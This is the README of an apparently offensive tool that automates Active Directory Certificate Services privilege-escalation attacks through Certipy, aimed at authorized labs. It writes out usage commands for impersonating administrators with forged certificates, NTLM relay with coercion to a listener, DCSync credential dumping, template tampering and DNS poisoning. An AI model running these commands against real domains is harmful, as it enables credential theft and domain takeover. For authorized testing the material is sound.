# ESC_Automate

ESC_Automate is a small wrapper around [Certipy](https://github.com/ly4k/Certipy) that takes some of the repetition out of AD CS exploitation. You point it at a domain, it runs `certipy find`, parses the results, and then asks which template or CA-level issue you want to abuse. From there it runs the certipy commands for you, in the right order, and authenticates with whatever certificate comes out the other end.

It is not magic and it is not a replacement for knowing what ESC1, ESC8 or ESC13 actually mean. It just saves you from typing the same six commands fifty times in a lab.

**Only use this on systems you own or have written permission to test.** The script changes templates, CA settings and user UPNs. Read the cleanup section at the bottom before you walk away from a box.

---

## What you need

I wrote and tested this on Kali. You will need:

- Python 3.8 or newer
- `colorama` (`pip3 install colorama`)
- `certipy-ad` v5, or the older `certipy` binary
- `netexec` (`nxc`), used for hostname lookups in the relay attacks
- impacket, including `impacket-secretsdump` and `impacket-dacledit` (or `dacledit.py`)
- `ldapsearch` from `ldap-utils`
- `openssl`
- `sudo`, because the ESC8 and ESC11 relays need to listen on privileged ports
- `proxychains` if you are pivoting

On Kali most of this is one command away:

```bash
sudo apt install certipy-ad netexec python3-impacket ldap-utils openssl
pip3 install colorama
```

Grab the repo and make the script executable:

```bash
git clone https://github.com/mineme3/ESC_Automate.git
cd ESC_Automate
chmod +x esc.py
```

The script looks for `certipy-ad` first and falls back to `certipy`. If you have Certipy somewhere else, pass `-b /path/to/certipy`.

---

## A quick run

Password auth:

```bash
python3 esc.py -d lab.local -u blwasp -p 'Password123!' \
  -v administrator -D 10.129.107.232 -t lab-dc.lab.local
```

Pass-the-hash:

```bash
python3 esc.py -d lab.local -u blwasp -H :f4ab68f27303bcb4024650d8fc5f973a \
  -v administrator -D 10.129.107.232 -t lab-dc.lab.local
```

Kerberos with a ccache you already have:

```bash
python3 esc.py -d lab.local -u blwasp -K blwasp.ccache \
  -v administrator -D 10.129.107.232 -t lab-dc.lab.local
```

Four flags are always required: `-d`, `-D`, `-u` and `-t`. The `-t` value is the CA's FQDN as it appears in the certificate, not the DC IP. It is required even when the selected attack does not actually use it, so keep it handy.

---

## Picking a credential

You only need one of these. If you pass more than one, the script picks them in this order:

1. `-K/--ccache` sets `KRB5CCNAME` and turns on Kerberos.
2. `-k/--kerberos` uses whatever ccache `KRB5CCNAME` already points at.
3. `-H/--hashes` for NTLM, either `:NTHASH` or `LMHASH:NTHASH`.
4. `-p/--password` for plaintext.

If you use `-k` without `-K`, export the cache first:

```bash
export KRB5CCNAME=/path/to/user.ccache
python3 esc.py -d lab.local -u blwasp -k ...
```

One gotcha: credentials get dropped into shell commands. A password with a single quote in it will break things.

---

## All the flags

| Flag | What it does |
|---|---|
| `-d, --domainname` | Domain name. Required. |
| `-D, --dcip` | Domain Controller IP. Required. |
| `-u, --username` | User you authenticate as. Required. |
| `-p, --password` | Password. |
| `-H, --hashes` | NTLM hash, `LMHASH:NTHASH` or `:NTHASH`. |
| `-k, --kerberos` | Use Kerberos from `KRB5CCNAME`. |
| `-K, --ccache` | Path to a ccache. Sets `KRB5CCNAME` and implies `-k`. |
| `-v, --victim` | Account to impersonate. Defaults to `administrator`. |
| `-t, --target` | CA FQDN, the DNS name in the certificate. Required. |
| `-5, --esc5` | Run the ESC5 path only. |
| `-10, --esc10` | Run an ESC10 path. You get asked which variant. |
| `-r, --revert` | Revert an ESC4 template change. |
| `-j, --json` | The JSON backup written during ESC4. Used with `-r`. |
| `-e, --templ` | Template name to revert. Used with `-r`. |
| `-pr, --proxy` | Adds `-dns-tcp -ns <dc-ip>` to certipy calls for proxychains. |
| `-rt, --relay-template` | Template for the ESC8/ESC11 relay. Defaults to `DomainController`. |
| `-T, --timeout` | Timeout in seconds passed to certipy as `-timeout`. |
| `-c, --certipyfile` | Reuse an existing `certipy find` text output. |
| `-b, --bin` | Certipy binary name or path. Auto-detected by default. |

`-j` and `-e` only make sense with `-r`, and `-r` needs both of them.

---

## How a run goes

First the script runs `certipy find` unless you gave it `-c`:

```bash
certipy-ad find -u '<user>@<domain>' <creds> -dc-ip <dc-ip> \
  -stdout -vulnerable -enabled | tee certipy_find_<timestamp>.txt
```

If you use `-pr`, it adds `-dns-tcp -ns <dc-ip>` and then runs find a second time without `-vulnerable -enabled`. That second pass is deliberate: proxychains sometimes mangles the filtered output, so the script trades speed for a more complete result.

The output gets parsed for the CA name, the certificate authority, template blocks, and any line starting with `ESC`. Template-level findings are attached to the template above them. Anything found before the first template block is treated as a CA-level issue.

If there are CA-level issues, you get asked whether you want to exploit one of ESC6, ESC7, ESC8, ESC11 or ESC16, or skip. After that, you get a numbered list of vulnerable templates. Pick one. If it only has one ESC, the script selects it for you; otherwise it asks which one you want.

Most paths finish with:

```bash
certipy-ad auth -pfx <victim>.pfx -dc-ip <dc-ip> -domain <domain>
```

That gives you a ccache for the impersonated account. ESC13 goes one step further and runs a DCSync with impacket using the TGT it just got.

---

## What is supported

| ESC | How you get there | What happens |
|---|---|---|
| ESC1 | Pick the template | Reads the victim SID, requests a cert with `-sid` and `-upn`, retries without `-sid` for older Certipy, then authenticates. |
| ESC2 | Pick the template | Asks whether you want the ESC1-style route (`e`), on-behalf-of (`o`), or both (`b`). |
| ESC3 | Pick the template | Gets an agent cert, then requests on behalf of `DOMAIN\victim` and also the local account, authenticating after each. |
| ESC4 | Pick the template | Writes the default template configuration, which leaves the template ESC1-vulnerable. Re-run the script to exploit it, then revert. |
| ESC5 | `-5` | Requests a `SubCA` cert, issues and retrieves it, and authenticates. Asks for the ADCS server IP. |
| ESC6 | CA-level prompt | Requests a `user` cert with the victim UPN and authenticates. |
| ESC7 | CA-level prompt | Enables `SubCA`, adds you as a CA officer, requests and issues a cert, then authenticates. |
| ESC8 | CA-level prompt | Starts `sudo -E certipy relay` against HTTP web enrollment. You run the coercion command it prints in another shell. |
| ESC9 | Pick the template | Checks the DACL with dacledit, grabs the victim NT hash via shadow credentials, swaps the victim UPN, requests a cert, restores the UPN, then authenticates. |
| ESC10 | `-10` | Asks for the CertificateMappingMethods variant (`c`), the StrongCertificateBindingEnforcement variant (`s`), or both (`b`). See the known issues below. |
| ESC11 | CA-level prompt | Same relay idea as ESC8 but over RPC enrollment. |
| ESC13 | Pick the template | Requests a cert with the linked issuance policy, authenticates, then DCSyncs the victim with the TGT. |
| ESC15 | Pick the template | Injects the Client Auth application policy into a V1 template (CVE-2024-49019). |
| ESC16 | CA-level prompt | Requests a `User` cert with the victim UPN and SID while the SID extension is disabled globally. |
| ESC17 | Pick the template | Requests a server-auth cert for a DNS name you give it, extracts the `.crt` and `.key`, and prints manual DNS poisoning and WSUS steps. |

Anything else Certipy reports is printed but gets a "no exploit logic written for this" message.

---

## Some common ways to run it

### Reusing an old find

If you already have a text dump from `certipy find -stdout`, skip enumeration:

```bash
python3 esc.py -d lab.local -u blwasp -p 'Password123!' \
  -D 10.129.107.232 -t lab-dc.lab.local \
  -c certipy_find_2026-12-07_10-00-00.txt
```

This has to be the text output, not the JSON file.

### Through proxychains

```bash
proxychains4 -q python3 esc.py -d lab.local -u blwasp -p 'Password123!' \
  -D 10.129.107.232 -t lab-dc.lab.local -pr
```

Run the whole script inside proxychains. `-pr` only tells Certipy to resolve names over TCP against the DC; it does not proxy anything by itself.

### ESC5

```bash
python3 esc.py -d lab.local -u blwasp -p 'Password123!' \
  -D 10.129.107.232 -t lab-dc.lab.local -5
```

If find did not give it a CA name, it asks for one. It also asks for the ADCS server IP and then uses the `SubCA` template.

### ESC10

```bash
python3 esc.py -d lab.local -u blwasp -p 'Password123!' \
  -D 10.129.107.232 -t lab-dc.lab.local -10
```

You get three choices: `c` for `CertificateMappingMethods = 0x4`, `s` for `StrongCertificateBindingEnforcement = 0`, or `b` for both. A normal user cannot read those registry keys, so this is a blind attempt. Unfortunately the ESC10 code currently has a bug, so read the known issues first.

### ESC8 and ESC11

Both start a relay and need root plus a second terminal.

1. The script asks for the ADCS endpoint IP and the machine to coerce (defaults to the DC).
2. It resolves the machine's subject DN with `nxc smb` and `ldapsearch`.
3. It prints the coercion command, something like:

   ```bash
   nxc smb <coerce_ip> -u <user> -p '<pass>' -M coerce_plus \
     -o LISTENER=<your_ip> ALWAYS=true
   ```

4. Run that in another shell while the relay is listening.
5. If a PFX is saved, the script notices and authenticates with it.

You can change the relay template with `-rt`, for example `-rt Machine`.

### ESC17

This one stops before doing the damage. It requests the certificate and splits it into a `.crt` and `.key`, then prints what to do next:

1. Download the CA certificate and convert it.
2. Build a chain: `cat <host>.crt ca.pem > <host>-fullchain.crt`.
3. Add a DNS record pointing the target name at your IP with `nsupdate -g`.
4. Start a rogue server, for example `wsuks --serve-only ...`.
5. Delete the DNS record when you are done.

You run those steps yourself.

---

## Reverting an ESC4 change

ESC4 replaces a template's config with Certipy's default and drops a JSON backup in the current directory. **Put it back when you are done.** That is not optional if you are on a shared range.

```bash
python3 esc.py -d lab.local -u blwasp -p 'Password123!' \
  -D 10.129.107.232 -t lab-dc.lab.local \
  -r -e <TemplateName> -j '<TemplateName>.json'
```

You can add `-c <find-output>` to skip running find again. The script looks the template up in the find output to make sure it exists, then runs:

```bash
certipy-ad template -u '<user>@<domain>' <creds> \
  -template <TemplateName> -write-configuration '<TemplateName>.json'
```

Answer `y` to both prompts. Note that the revert command does not pass `-dc-ip` or `-target`. If name resolution is not working, run the same Certipy command by hand with `-dc-ip`.

---

## Files it leaves behind

Run the script from a directory where you are happy to have these:

| File | Where it comes from |
|---|---|
| `certipy_find_<YYYY-MM-DD_HH-MM-SS>.txt` | Every find run, via `tee` |
| `<victim>.pfx` | Certificate requests using the victim's UPN or SID |
| `<username>.pfx` | The agent cert from ESC2 and ESC3 |
| `<victim>.ccache`, `<username>.ccache` | `certipy auth` output |
| `<template>.json` | ESC4 backup, needed for the revert |
| `<host>.crt`, `<host>.key` | ESC17 extraction |

---

## Things that will bite you

- **ESC10 is broken in the current script.** `run_esc10()` and `run_esc10_2()` build their request with `-ca {ca}`, but there is no global `ca` variable. The CA name only exists locally in `main()`, so the request step dies with a `NameError`. Until that is fixed, run the request by hand with `certipy-ad req ... -ca <CA_NAME> -template user`, or patch those two functions to take the CA name as an argument.
- **ESC4 revert does not pass `-dc-ip` or `-target`.** It usually works if DNS is fine, but on a lab network you may need to run the command manually.
- **Credentials go through the shell.** Avoid single quotes and shell metacharacters in passwords.
- **CA-level parsing depends on output order.** An ESC line is treated as CA-level only if it appears before the first `Template Name:` block.
- **ESC4 is a two-step thing by design.** The first run makes the template vulnerable and stops. Run the script again to exploit it as ESC1.
- **The find output must be text.** `-c` expects the `-stdout` output with `Template Name:` and `Certificate Authorities:` sections, not Certipy's JSON.

If something fails, check these first:

| Problem | Likely fix |
|---|---|
| `Neither certipy-ad nor certipy found in PATH` | Install certipy-ad or pass `-b /path/to/certipy`. |
| `Either -p/--password, -H/--hashes, or -k/--kerberos is required` | You did not pass a credential. |
| `--json can only be used with --revert` | Drop `-j` or `-e` unless you are reverting. |
| Kerberos auth fails | Check that `KRB5CCNAME` points to a valid, unexpired ccache. |
| Nothing gets parsed from `-c` | Make sure it is the text output, not JSON. |
| The relay will not start | Check `sudo -E`, the port, and that `KRB5CCNAME` survives sudo. |
| Proxy mode still misses templates | Run find separately and pass the file with `-c`. |

---

## Cleanup

Before you leave:

- Revert ESC4 templates with `-r -e <template> -j <template>.json`.
- Check that ESC9 and ESC10 put the victim UPN back. The script tries, but verify.
- Remove any CA officer rights you added and disable `SubCA` if ESC7 enabled it.
- Delete DNS records you added during ESC17.
- Remove `.pfx`, `.ccache`, `.json`, `.crt` and `.key` files from shared systems.
- Let issued certificates expire, or revoke them if you can.

---

## Credit

Almost all of the actual work is done by [Certipy](https://github.com/ly4k/Certipy), written by Oliver Lyak. The rest leans on [netexec](https://github.com/Pennyw0rth/NetExec) and [impacket](https://github.com/fortra/impacket). Go read the [Certipy wiki](https://github.com/ly4k/Certipy/wiki) if you want to understand the ESCs rather than just fire them.

Repo: <https://github.com/mineme3/ESC_Automate>
